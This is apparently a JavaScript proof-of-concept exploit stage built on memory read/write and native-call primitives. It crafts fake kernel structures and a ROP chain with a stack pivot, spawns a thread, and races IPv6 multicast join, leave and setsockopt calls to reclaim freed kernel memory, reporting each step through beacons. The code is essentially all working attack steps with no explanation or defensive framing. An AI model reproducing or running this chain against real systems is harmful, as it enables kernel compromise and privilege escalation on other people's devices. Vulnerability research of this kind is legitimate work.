// Race/reclaim driven from poc_prepare via native_call so every step is
// beaconed+flushed before a potential panic.
function poc_prepare(){
  const t=native_context.targets,b=Number(t.errno_fn)-OFFSETS.lk_errno;
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const w=(a,v)=>write64(a,v);

  const rqA=m(20);w(rqA,0x2ff);w(rqA+12,0xadde0000);w(rqA+16,1);
  const rqB=m(20);w(rqB,0x2ff);w(rqB+12,0xbeef0000);w(rqB+16,1);
  const mfA=m(0x118);w(mfA,1);w(mfA+4,1);w(mfA+8,1);w(mfA+0x10,0x1c1c);w(mfA+0x18,0x2ff);w(mfA+0x24,0xadde0000);
  const scA=mfA+0x98;w(mfA+0x90,scA);w(scA,0x1c1c);w(scA+8,0xb80d0120);w(scA+0x14,0x01000000);
  const mfB=m(0x198);w(mfB,1);w(mfB+4,1);w(mfB+8,2);w(mfB+0x10,0x1c1c);w(mfB+0x18,0x2ff);w(mfB+0x24,0xbeef0000);
  const scB=mfB+0x98;w(mfB+0x90,scB);w(scB,0x1c1c);w(scB+128,0x1c1c);w(scB+48,0x1000);

  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x40),ts=m(0x10);
  w(ts,0);w(ts+8,50000000);
  const H=st+0x400;let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
  pr(t.pop_rax,0x69);pr(t.pop_rdi,5);pr(t.pop_rsi,41);pr(t.pop_rdx,74);pr(t.pop_rcx,mfA);pr(t.pop_r8,0x98);pr(t.pop_r9,0);
  e(t.syscall_wrapper);e(t.pop_rsp);e(H);
  const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);
  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8},{tag:'rqB',addr:rqB,length:20}];

  const step=(tag,addr,args,rax)=>{try{const r=native_call(addr,args,RESULT_OFF,rax);beacon('RACE',tag+'|ret=0x'+r.toString(16));flush_beacons();}catch(e){beacon('RACE_ERR',tag+'|'+String(e&&e.message||e).slice(0,80));flush_beacons();}};
  step('skA',t.syscall_wrapper,[28,2,0],SYSCALL.socket);
  step('joinA',t.syscall_wrapper,[5,41,12,rqA,20],SYSCALL.setsockopt);
  step('skB',t.syscall_wrapper,[28,2,0],SYSCALL.socket);
  step('joinB',t.syscall_wrapper,[6,41,12,rqB,20],SYSCALL.setsockopt);
  step('thr',b+0x1d470,[p,0x68],null);
  step('sleep',t.syscall_wrapper,[ts,0],SYSCALL.nanosleep);
  step('leaveA',t.syscall_wrapper,[5,41,13,rqA,20],SYSCALL.setsockopt);
  step('reclaimB',t.syscall_wrapper,[6,41,74,mfB,0x198],SYSCALL.setsockopt);
  step('post',t.syscall_wrapper,[ts,0],SYSCALL.nanosleep);
}
function poc_run(){
  return [{address:native_context.targets.errno_fn,args:[],tag:'errno'}];
}
